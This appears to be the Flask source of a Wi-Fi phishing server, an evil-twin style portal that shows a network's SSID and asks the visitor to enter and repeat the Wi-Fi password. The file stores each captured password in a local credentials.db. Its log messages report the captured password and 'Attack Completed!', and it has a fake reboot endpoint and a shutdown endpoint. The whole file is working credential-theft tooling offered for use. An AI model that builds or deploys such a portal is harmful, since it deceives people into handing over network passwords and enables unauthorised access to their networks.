from flask import (
    Flask, render_template, request, abort
)
import sqlite3
import os
from dotenv import load_dotenv
import signal
import time
from werkzeug.exceptions import HTTPException
from init_db import init_db, INSERT_QUERY
import logging


load_dotenv()
init_db()

logger = logging.getLogger(__name__)
logger.setLevel(logging.DEBUG)
handler = logging.StreamHandler()
handler.setLevel(logging.DEBUG)
formatter = logging.Formatter(
    '\033[92m%(asctime)s - %(name)s - %(levelname)s - %(message)s\033[0m'
)
handler.setFormatter(formatter)
logger.addHandler(handler)

SSID = os.getenv('SSID')

app = Flask(__name__)

@app.route('/', methods=['GET', 'POST'])
def index():
    if request.method == 'POST':
        password1 = request.form['password']
        password2 = request.form['repeat_password']
        if password1 == password2:
            with sqlite3.connect('credentials.db') as connection:
                cursor = connection.cursor()
                cursor.execute(INSERT_QUERY, (SSID, password1))
                connection.commit()
            logger.info(f"Received Password for {SSID}! Check out credentials.db")
            return render_template('index.html', ssid=SSID, valid_form=True)
        else:
            return render_template('index.html', ssid=SSID, valid_form=False,
                                   error='Passwords must match')
    return render_template('index.html', ssid=SSID)

@app.route('/reboot', methods=['POST'])
def fake_reboot():
    abort(503)

@app.route('/shutdown_endpoint', methods=['POST'])
def handle_shutdown():
    logger.info("Attack Completed! Shutting Down...")
    time.sleep(3)
    os.kill(os.getpid(), signal.SIGINT)
    return "Server is shutting down...", 200

@app.errorhandler(HTTPException)
def handle_http_exception(e):
    return render_template('http_exception.html', error=e), e.code


if __name__ == '__main__':
    app.run()